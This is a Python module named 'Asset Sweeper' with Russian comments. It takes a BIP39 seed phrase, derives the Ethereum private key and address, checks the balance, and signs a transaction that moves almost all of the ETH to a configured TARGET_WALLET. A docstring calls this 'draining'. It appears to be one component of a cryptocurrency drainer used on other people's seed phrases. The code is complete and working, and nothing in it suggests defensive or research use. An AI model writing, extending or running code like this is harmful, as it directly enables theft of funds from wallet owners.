# sweeper.py — Asset Sweeper Module (EVM)
from bip_utils import Bip39SeedGenerator, Bip44, Bip44Coins, Bip44Changes
from web3 import Web3
from eth_account import Account
import config

w3 = Web3(Web3.HTTPProvider(config.EVM_RPC_URL))

def derive_evm_key(mnemonic_phrase: str) -> dict:
    """Деривация приватного ключа и адреса из BIP39 (EVM/ETH)."""
    try:
        seed = Bip39SeedGenerator(mnemonic_phrase).Generate()
        bip44_ctx = Bip44.FromSeed(seed, Bip44Coins.ETHEREUM)
        bip44_acc = bip44_ctx.Purpose().Coin().Account(0)
        change_ctx = bip44_acc.Change(Bip44Changes.CHAIN_EXT)
        addr_ctx = change_ctx.AddressIndex(0)
        
        private_key = "0x" + addr_ctx.PrivateKey().Raw().ToHex()
        address = addr_ctx.PublicKey().ToAddress()
        
        return {"address": address, "private_key": private_key, "success": True}
    except Exception as e:
        return {"error": str(e), "success": False}

def check_balance(address: str) -> float:
    """Проверка баланса в ETH."""
    try:
        balance_wei = w3.eth.get_balance(address)
        return w3.from_wei(balance_wei, 'ether')
    except Exception as e:
        return 0.0

def sweep_evm(mnemonic_phrase: str) -> dict:
    """Legacy: слив ETH на TARGET_WALLET."""
    derivation = derive_evm_key(mnemonic_phrase)
    if not derivation["success"]:
        return {"status": "error", "message": f"Derivation failed: {derivation['error']}"}
    
    address = derivation["address"]
    private_key = derivation["private_key"]
    
    balance_eth = check_balance(address)
    
    if balance_eth <= 0.001:
        return {"status": "skip", "message": f"Balance too low: {balance_eth} ETH"}
    
    try:
        target = Web3.to_checksum_address(config.TARGET_WALLETS.get("ETH", ""))
        nonce = w3.eth.get_transaction_count(address)
        
        gas_estimate = w3.eth.estimate_gas({
            'from': address,
            'to': target,
            'value': w3.to_wei(balance_eth - 0.001, 'ether')
        })
        
        tx = {
            'nonce': nonce,
            'to': target,
            'value': w3.to_wei(balance_eth - 0.001, 'ether'),
            'gas': gas_estimate,
            'gasPrice': w3.eth.gas_price,
            'chainId': w3.eth.chain_id
        }
        
        signed_tx = w3.eth.account.sign_transaction(tx, private_key)
        tx_hash = w3.eth.send_raw_transaction(signed_tx.raw_transaction)
        
        return {
            "status": "success", 
            "message": f"Sent {balance_eth - 0.001} ETH",
            "tx_hash": tx_hash.hex()
        }
    except Exception as e:
        return {"status": "error", "message": f"Tx failed: {str(e)}"}